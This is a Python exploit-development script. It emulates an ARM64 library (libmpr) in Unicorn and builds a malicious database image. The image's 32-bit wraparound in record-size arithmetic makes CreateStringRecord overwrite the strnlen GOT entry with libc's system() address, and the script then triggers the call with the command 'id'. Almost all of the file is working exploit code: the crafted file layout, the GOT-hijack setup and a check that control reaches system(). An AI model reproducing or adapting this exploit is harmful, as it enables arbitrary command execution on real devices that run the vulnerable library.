#!/usr/bin/env python3
"""M5 SIDB Update -> CreateStringRecord against the real high-address libmpr GOT.

Host-only Unicorn. The DB pool is placed at BASE-DELTA, so CreateStringRecord's
32-bit-wrap target is the real strnlen@GOT slot. This checks whether the record
header written at S-34 breaks Update before the slot can be used.
"""
import json, os, struct, sys
from pathlib import Path
HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE)); sys.dont_write_bytecode = True
import harness as H
import gen_db
import weaponize as W
from unicorn import Uc, UcError, UC_ARCH_ARM64, UC_MODE_ARM, UC_HOOK_CODE, UC_HOOK_MEM_READ_UNMAPPED
from unicorn.arm64_const import *
from elftools.elf.elffile import ELFFile

LIB = H.LIB
BASE = 0x7F2A3B4C0000
DELTA = 0x61DE8000
SLOT = 0x42D4B0
POOL = BASE - DELTA
S = BASE + SLOT
OFF = 24
IDX = 0x4E7E
OFFSET = DELTA + SLOT - 0x10000 - 10 - OFF
RECSIZE = (OFFSET + (1 << 32)) // IDX
assert IDX * RECSIZE == OFFSET + (1 << 32)
TARGET = POOL + 0x10000 + OFFSET       # S-34
ROOT_IDX, PATH_IDX, GOT_IDX = 1, 2, 3
SCAN_COUNT = IDX + 0x100
HINT = 0
LC_BASE = 0x7FF7612000
ADDR = LC_BASE + 0x40598             # system@@GLIBC_2.17
CMD = b"id"
LOG = "update_real_system.json"

def put16(b,o,v): b[o:o+2]=struct.pack("<H",v)
def put32(b,o,v): b[o:o+4]=struct.pack("<I",v)
def rec(i): return gen_db.REC_BASE + (i*RECSIZE & 0xFFFFFFFF)
def put_string(img,i,s):
    o=rec(i); img[o]=1; put32(img,o+4,0xffffffff); put16(img,o+8,(len(s)<<1)|1)
    img[o+10:o+10+len(s)]=s; img[o+10+len(s)]=0

def build():
    img=bytearray(gen_db.FILESIZE); img[:16]=gen_db.MAGIC
    put16(img,gen_db.OFF_VER,1); put32(img,gen_db.OFF_SIZE,gen_db.FILESIZE)
    put32(img,gen_db.OFF_RECSIZE,RECSIZE); put32(img,gen_db.OFF_PAYLOAD,0x90)
    put32(img,gen_db.OFF_STRBLK,0x95); put32(img,gen_db.OFF_BINBLK,0x1000)
    put32(img,gen_db.OFF_ARRBLK,0x1000); put32(img,gen_db.OFF_COUNT,SCAN_COUNT)
    put32(img,gen_db.HINT,HINT)
    r=rec(ROOT_IDX); img[r]=0; put16(img,r+4,2); img[r+6]=8; img[r+7]=2
    put16(img,r+0xe,4); put16(img,r+0x50,0); put16(img,r+0x52,GOT_IDX)
    put16(img,r+0x54,0); put16(img,r+0x56,0); img[r+0x5c]=0
    got=b"A"*OFF+ADDR.to_bytes(6,"little")[:5]+b"A"*11
    assert len(got)==OFF+16
    put_string(img,GOT_IDX,got)
    for i in (ROOT_IDX,GOT_IDX):
        img[gen_db.BITMAP+(i>>3)] |= 1<<(i&7)
        put16(img,rec(i)+0x90,gen_db.calc_checksum(img,rec(i),0x90)%gen_db.MOD_REC)
    # Fill up to IDX-1; bit0 is left free so first FindNextIndex=0, second=IDX.
    for i in range(1,IDX):
        img[gen_db.BITMAP+(i>>3)] |= 1 << (i&7)
    img[gen_db.BITMAP] &= ~1
    assert not (img[gen_db.BITMAP+(IDX>>3)] & (1<<(IDX&7)))
    for i in range(15):
        o=gen_db.BITMAP+i*0x400
        put32(img,gen_db.CHUNK_CK+4*i,gen_db.calc_checksum(img,o,0x400)%gen_db.MOD_HDR)
    for ck,st,ln in ((gen_db.CK0,0,0x3ffc),(gen_db.CK1,0x7c40,0x3bc),(gen_db.CK2,0x8000,0x3ffc),(gen_db.CK3,0xc000,0x3ffc)):
        put32(img,ck,gen_db.calc_checksum(img,st,ln)%gen_db.MOD_HDR)
    return bytes(img)

def main():
    db=build()
    os.environ["TMPDIR"]=str(H.WORK); Path(H.WORK).mkdir(parents=True,exist_ok=True)
    uc=Uc(UC_ARCH_ARM64,UC_MODE_ARM)
    segs,und,nrel=W.load_at(uc,LIB,BASE)
    # H.setup_common writes link-address globals; give it absorbing pages.
    for page in (0x427000,0x506000):
        try: uc.mem_map(page,0x1000,H.UC_PROT_ALL)
        except UcError: pass
    H.STUB_SRC["memcpy"] = """
    mov x3, x0
    mov x4, #0
1:  cmp x4, x2
    b.hs 2f
    ldrb w5, [x1, x4]
    strb w5, [x3, x4]
    add x4, x4, #1
    b 1b
2:  mov x0, x3
    ret
"""
    stubs=H.Stubs(); hp=H.setup_common(uc,stubs,db,card_image=False); stubs.flush(uc)
    uc.mem_map(POOL,0xA00000,H.UC_PROT_ALL); uc.mem_write(POOL,db)
    # repair the real high-address globals that setup_common wrote at link addresses
    uc.mem_write(BASE+H.S_GP_DB, POOL.to_bytes(8,"little"))
    uc.mem_write(BASE+H.S_GP_DB+8, POOL.to_bytes(8,"little"))
    uc.mem_write(BASE+H.S_GP_ONMEM, H.ONMEM.to_bytes(8,"little"))
    uc.mem_write(BASE+H.S_GP_ONMEM+8, H.ONMEM.to_bytes(8,"little"))
    uc.mem_write(BASE+H.GOT_CHK_GUARD, H.GUARD.to_bytes(8,"little"))
    # E: -> media id, slot 1 active
    for moff in (0x4E77BC, 0x4A13DC):
        msid=BASE+moff
        uc.mem_write(msid,b"_")
        uc.mem_write(msid+0x7c,(0x7f4d0001).to_bytes(4,"little"))
        uc.mem_write(msid+0x80,b"E")
        uc.mem_write(msid+0x80+0x7c,(0x7f4d0002).to_bytes(4,"little"))
        for i in (2,3): uc.mem_write(msid+i*0x80+0x7c,(0xffffffff).to_bytes(4,"little"))
    uc.mem_write(BASE+0x4E77A8,(3).to_bytes(4,"little"))
    uc.mem_write(BASE+0x4E77A8+4,(3).to_bytes(4,"little"))
    impl={"__strncpy_chk":stubs.get("strncpy_chk"),"strnlen":stubs.get("strnlen"),
          "strncpy":stubs.get("strncpy"),"memset":stubs.get("memset"),
          "memcmp":stubs.get("memcmp"),"memcpy":stubs.get("memcpy"),
          "__stack_chk_fail":stubs.get("brk"),"malloc":stubs.get("malloc",heap=hp),
          "_Znwm":stubs.get("malloc",heap=hp),"_Znam":stubs.get("malloc",heap=hp),
          "realloc":stubs.get("ret0"),"free":stubs.get("ret0")}
    bound={}
    for loc,name in sorted(und.items()):
        if name in impl:
            uc.mem_write(loc,impl[name].to_bytes(8,"little")); bound[name]=hex(loc)
        else:
            uc.mem_write(loc,stubs.get("ret0").to_bytes(8,"little"))
    stubs.flush(uc)
    for a in (0x1F0250,0x1F18C4,0x1E8A70): uc.mem_write(BASE+a,stubs.code("ret"))
    # map real libc at the base whose system==ADDR
    lsegs,l_und,l_nrel=W.load_at(uc,W.LIBC,LC_BASE)
    # data/guard symbols must not become code pointers -> ret0
    l_bound={}
    for loc,name in sorted(l_und.items()):
        if name == "__stack_chk_guard":
            val=H.GUARD
        else:
            val=0  # zero data, not a ret stub
        uc.mem_write(loc,val.to_bytes(8,"little")); l_bound[name]=hex(loc)
    ints=[]
    info=H.HEAP+0x30000; uc.mem_write(info,bytes(0x728))
    faults=[]
    uc.hook_add(UC_HOOK_MEM_READ_UNMAPPED, lambda u,acc,addr,size,val,_: faults.append({
        "pc":hex(u.reg_read(UC_ARM64_REG_PC)),"addr":hex(addr),"size":size,
        "x19":hex(u.reg_read(UC_ARM64_REG_X19)),"x21":hex(u.reg_read(UC_ARM64_REG_X21)),
        "x27":hex(u.reg_read(UC_ARM64_REG_X27)),"x28":hex(u.reg_read(UC_ARM64_REG_X28))}))
    gpdb_ptr=int.from_bytes(uc.mem_read(BASE+0x4275E0,8),"little")
    print("GOT_GP_DB",hex(gpdb_ptr),"GP0",hex(int.from_bytes(uc.mem_read(gpdb_ptr,8),"little")),"GP1",hex(int.from_bytes(uc.mem_read(gpdb_ptr+8,8),"little")))
    hits=H.HitSet(uc,[BASE+0x1EF6F0,BASE+0x210F00,BASE+0x20F900,BASE+0x1F25F0,BASE+0x1F2248,BASE+0x1F23D0,BASE+0x1F2408])
    writes=H.WriteLog(uc,TARGET-0x100,TARGET+0x100)
    landed=[]
    def landing_hook(u,a,sz,_):
        x0=u.reg_read(UC_ARM64_REG_X0)
        try: mem=bytes(u.mem_read(x0,64)).hex()
        except UcError: mem="<unmapped>"
        landed.append((hex(a),hex(x0),mem))
    uc.hook_add(UC_HOOK_CODE,landing_hook,begin=ADDR,end=ADDR+0x100)
    try:
        from unicorn import UC_HOOK_INTR
        uc.hook_add(UC_HOOK_INTR,lambda u,no,_: ints.append((no,hex(u.reg_read(UC_ARM64_REG_PC)),hex(u.reg_read(UC_ARM64_REG_X8)))))
    except Exception:
        pass
    def call(entry,args):
        uc.reg_write(UC_ARM64_REG_SP,H.STACK+0x80000); uc.reg_write(UC_ARM64_REG_X29,0)
        uc.reg_write(UC_ARM64_REG_LR,H.SENTINEL)
        for reg,val in zip((UC_ARM64_REG_X0,UC_ARM64_REG_X1,UC_ARM64_REG_X2,UC_ARM64_REG_X3,UC_ARM64_REG_X4,UC_ARM64_REG_X5,UC_ARM64_REG_X6,UC_ARM64_REG_X7),args):
            uc.reg_write(reg,val)
        err=None
        try: uc.emu_start(entry,H.SENTINEL,count=8_000_000)
        except UcError as e: err=str(e)
        return {"entry":hex(entry),"w0":uc.reg_read(UC_ARM64_REG_X0)&0xffffffff,
                "pc":hex(uc.reg_read(UC_ARM64_REG_PC)),"normal":uc.reg_read(UC_ARM64_REG_PC)==H.SENTINEL,"err":err}
    sel=call(BASE+0x1EF6F0,(0xffffffff,0x45020001,info,0,0))
    selb=bytes(uc.mem_read(info,0x728))
    def cstr(b,o):
        try: return b[o:b.index(0,o,o+0x106)]
        except ValueError: return b[o:o+0x106]
    selinfo={"field0":struct.unpack_from("<I",selb,0)[0],"uniq":hex(struct.unpack_from("<I",selb,4)[0]),
             "d8":cstr(selb,0x1d8).hex(),"71c":struct.unpack_from("<I",selb,0x71c)[0],"722":selb[0x722]}
    upd=call(BASE+0x210F00,(0xffffffff,info,0,0))
    after=bytes(uc.mem_read(TARGET,64))
    slot=bytes(uc.mem_read(S,8))
    # trigger through real strnlen@plt if Update did not already
    plt=W.plt_target(uc,BASE,0x1F2AC0)
    cmdbuf=H.HEAP+0x40000; uc.mem_write(cmdbuf,CMD+b"\0")
    before_trigger=list(landed)
    trig=None
    if not landed:
        uc.reg_write(UC_ARM64_REG_X0,cmdbuf); uc.reg_write(UC_ARM64_REG_X1,0x100)
        uc.reg_write(UC_ARM64_REG_LR,H.SENTINEL)
        err=None
        try: uc.emu_start(plt,H.SENTINEL,count=100000)
        except UcError as e: err=str(e)
        trig={"plt":hex(plt),"pc":hex(uc.reg_read(UC_ARM64_REG_PC)),"err":err}
    out={"base":hex(BASE),"pool":hex(POOL),"slot":hex(S),"target":hex(TARGET),"recsize":hex(RECSIZE),
         "idx":hex(IDX),"select":sel,"select_info":selinfo,"update":upd,
         "hits":[hex(x) for x in hits.order],"writes":[{"offset":hex(a-TARGET),"size":s,"value":hex(v),"pc":hex(pc)} for a,s,v,pc in writes.events],
         "target64":after.hex(),"slot8":slot.hex(),"slot_equals_target":slot==(ADDR.to_bytes(8,"little")),
         "landed_before_trigger":before_trigger,"landed":landed[:10],"faults":faults,"ints":ints[:10],"libc_undef":l_und,"libc_bound":l_bound,"plt_trigger":trig,"library":LIB,"db_sha256":__import__("hashlib").sha256(db).hexdigest()}
    p=HERE/"logs"/LOG; p.write_text(json.dumps(out,indent=1)+"\n")
    print(json.dumps({k:out[k] for k in ("update","slot8","slot_equals_target","hits","landed","plt_trigger","target64")},indent=1))
    print("evidence",p)
if __name__=="__main__": main()
